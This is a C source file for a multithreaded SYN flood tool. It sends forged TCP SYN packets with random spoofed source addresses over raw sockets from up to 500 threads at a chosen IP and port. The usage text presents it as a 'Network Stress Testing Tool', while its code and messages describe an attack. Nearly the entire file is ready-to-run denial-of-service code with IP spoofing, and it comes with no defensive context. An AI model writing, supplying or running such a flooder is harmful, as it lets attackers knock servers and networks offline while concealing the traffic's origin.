#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <pthread.h>
#include <time.h>
#include <signal.h>

#define MAX_THREADS 500
#define PACKET_SIZE 1024

// Global variable to control attack duration
volatile sig_atomic_t keep_attacking = 1;

// Structure to hold thread arguments
typedef struct {
    char target_ip[16];
    int target_port;
    int thread_id;
    int attack_time;  // Attack duration in seconds
} thread_args;

// Signal handler for graceful termination
void handle_signal(int sig) {
    keep_attacking = 0;
    printf("\nSignal received, stopping attack...\n");
}

// Function to create raw socket
int create_raw_socket() {
    int sock = socket(AF_INET, SOCK_RAW, IPPROTO_TCP);
    if(sock < 0) {
        perror("Could not open raw socket");
        exit(EXIT_FAILURE);
    }
    
    int one = 1;
    const int *val = &one;
    if(setsockopt(sock, IPPROTO_IP, IP_HDRINCL, val, sizeof(one)) < 0) {
        perror("Failed to set IP_HDRINCL");
        close(sock);
        exit(EXIT_FAILURE);
    }
    
    return sock;
}

// Function to calculate checksum
unsigned short checksum(unsigned short *ptr, int nbytes) {
    register long sum;
    unsigned short oddbyte;
    register short answer;

    sum = 0;
    while (nbytes > 1) {
        sum += *ptr++;
        nbytes -= 2;
    }

    if (nbytes == 1) {
        oddbyte = 0;
        *((u_char*)&oddbyte) = *(u_char*)ptr;
        sum += oddbyte;
    }

    sum = (sum >> 16) + (sum & 0xffff);
    sum += (sum >> 16);
    answer = (short)~sum;
    
    return answer;
}

// Function to generate random IP for spoofing
unsigned int random_ip() {
    return (rand() % 255) + 
           ((rand() % 255) << 8) + 
           ((rand() % 255) << 16) + 
           ((rand() % 255) << 24);
}

// Function to craft and send TCP packets
void send_tcp_packets(thread_args *args) {
    int sock = create_raw_socket();
    
    // Buffer for our packet
    char packet[PACKET_SIZE];
    memset(packet, 0, PACKET_SIZE);
    
    // IP header
    struct iphdr *ip = (struct iphdr *) packet;
    struct tcphdr *tcp = (struct tcphdr *) (packet + sizeof(struct iphdr));
    
    struct sockaddr_in sin;
    sin.sin_family = AF_INET;
    sin.sin_port = htons(args->target_port);
    sin.sin_addr.s_addr = inet_addr(args->target_ip);
    
    printf("Thread %d: Starting attack on %s:%d for %d seconds\n", 
           args->thread_id, args->target_ip, args->target_port, args->attack_time);
    
    time_t start_time = time(NULL);
    time_t current_time;
    int packets_sent = 0;
    
    // Send packets for the specified duration
    do {
        // Fill in the IP Header with random source IP
        ip->ihl = 5;
        ip->version = 4;
        ip->tos = 0;
        ip->tot_len = sizeof(struct iphdr) + sizeof(struct tcphdr);
        ip->id = htons(rand() % 65535); // Random ID
        ip->frag_off = 0;
        ip->ttl = 255;
        ip->protocol = IPPROTO_TCP;
        ip->check = 0;
        ip->saddr = random_ip(); // Random source IP
        ip->daddr = sin.sin_addr.s_addr;
        
        // TCP header
        tcp->source = htons(rand() % 65535); // Random source port
        tcp->dest = htons(args->target_port);
        tcp->seq = rand(); // Random sequence number
        tcp->ack_seq = 0;
        tcp->doff = 5;
        tcp->fin = 0;
        tcp->syn = 1; // SYN packet
        tcp->rst = 0;
        tcp->psh = 0;
        tcp->ack = 0;
        tcp->urg = 0;
        tcp->window = htons(5840);
        tcp->check = 0;
        tcp->urg_ptr = 0;
        
        // IP checksum
        ip->check = checksum((unsigned short *) packet, sizeof(struct iphdr));
        
        // TCP checksum would be more complex but we'll skip for simplicity
        
        if (sendto(sock, packet, ip->tot_len, 0, 
                   (struct sockaddr *)&sin, sizeof(sin)) < 0) {
            perror("sendto failed");
        }
        packets_sent++;
        
        // Small delay to avoid overwhelming the system
        usleep(1000);
        
        current_time = time(NULL);
    } while (keep_attacking && (args->attack_time == 0 || 
                               (current_time - start_time < args->attack_time)));
    
    printf("Thread %d: Sent %d packets\n", args->thread_id, packets_sent);
    close(sock);
}

// Thread function
void *attack_thread(void *arg) {
    thread_args *args = (thread_args *)arg;
    send_tcp_packets(args);
    pthread_exit(NULL);
}

// Print usage information
void print_usage(char *program_name) {
    printf("Network Stress Testing Tool\n");
    printf("Usage: %s <target_ip> <port> <threads> <time_seconds>\n", program_name);
    printf("Example: %s 192.168.1.100 80 100 60 (attack for 60 seconds)\n", program_name);
    printf("Example: %s 192.168.1.100 80 100 0 (run until Ctrl+C)\n", program_name);
    printf("Note: This tool must be run with root privileges\n");
}

int main(int argc, char *argv[]) {
    if (argc < 5) {
        print_usage(argv[0]);
        exit(EXIT_FAILURE);
    }
    
    // Check if running as root
    if (geteuid() != 0) {
        printf("This program must be run as root (for raw socket access)\n");
        exit(EXIT_FAILURE);
    }
    
    // Set up signal handling for graceful termination
    signal(SIGINT, handle_signal);
    signal(SIGTERM, handle_signal);
    
    // Seed random number generator
    srand(time(NULL));
    
    char *target_ip = argv[1];
    int target_port = atoi(argv[2]);
    int num_threads = atoi(argv[3]);
    int attack_time = atoi(argv[4]);
    
    if (num_threads > MAX_THREADS) {
        printf("Thread count too high. Maximum is %d\n", MAX_THREADS);
        exit(EXIT_FAILURE);
    }
    
    if (attack_time == 0) {
        printf("Running continuous attack until stopped (Ctrl+C)\n");
    } else {
        printf("Starting attack on %s:%d with %d threads for %d seconds\n", 
               target_ip, target_port, num_threads, attack_time);
    }
    
    pthread_t threads[num_threads];
    thread_args thread_args_arr[num_threads];
    
    // Create threads
    for (int i = 0; i < num_threads; i++) {
        thread_args_arr[i].thread_id = i;
        strncpy(thread_args_arr[i].target_ip, target_ip, 16);
        thread_args_arr[i].target_port = target_port;
        thread_args_arr[i].attack_time = attack_time;
        
        if (pthread_create(&threads[i], NULL, attack_thread, 
                           (void *)&thread_args_arr[i]) != 0) {
            perror("Failed to create thread");
            return EXIT_FAILURE;
        }
    }
    
    // Wait for all threads to complete
    for (int i = 0; i < num_threads; i++) {
        pthread_join(threads[i], NULL);
    }
    
    printf("Attack completed.\n");
    return EXIT_SUCCESS;
}